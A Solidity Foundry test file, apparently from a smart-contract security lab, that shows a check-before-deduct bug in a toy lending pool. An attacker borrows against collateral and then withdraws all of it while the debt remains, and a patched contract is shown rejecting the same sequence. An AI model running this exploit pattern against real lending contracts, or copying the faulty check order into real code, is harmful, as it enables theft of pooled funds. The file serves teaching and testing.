// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {MiniLending} from "../src/lab5-check-order/MiniLending.sol";
import {MiniLendingFixed} from "../src/lab5-check-order/MiniLendingFixed.sol";

contract Lab5CheckOrderTest is Test {
    MiniLending pool;
    address attacker = makeAddr("attacker");

    function setUp() public {
        pool = new MiniLending{value: 100 ether}(); // quy co san 100 ether de cho vay
        vm.deal(attacker, 15 ether);
    }

    function test_AttackWorksOnVulnerable() public {
        vm.startPrank(attacker);
        pool.depositCollateral{value: 15 ether}(); // the chap 15 ether
        pool.borrow(10 ether); // vay 10 ether, vua du 150%

        // _isHealthy duoc kiem tra truoc khi collateral bi tru, nen van dung
        // collateral cu (15 ether) de qua check, roi moi tru va chuyen tien.
        pool.withdrawCollateral(15 ether);
        vm.stopPrank();

        // attacker lay lai duoc toan bo 15 ether the chap ma van con no 10 ether.
        assertEq(attacker.balance, 25 ether);
        assertEq(pool.debt(attacker), 10 ether);
        assertEq(pool.collateral(attacker), 0);
    }

    function test_AttackFailsOnFixed() public {
        MiniLendingFixed poolFixed = new MiniLendingFixed{value: 100 ether}();

        vm.startPrank(attacker);
        poolFixed.depositCollateral{value: 15 ether}();
        poolFixed.borrow(10 ether);

        // collateral bi tru truoc, con lai 0, nen _isHealthy tinh tren
        // collateral = 0, debt = 10 ether se tra ve false, revert ngay.
        vm.expectRevert("Position not healthy");
        poolFixed.withdrawCollateral(15 ether);
        vm.stopPrank();
    }
}
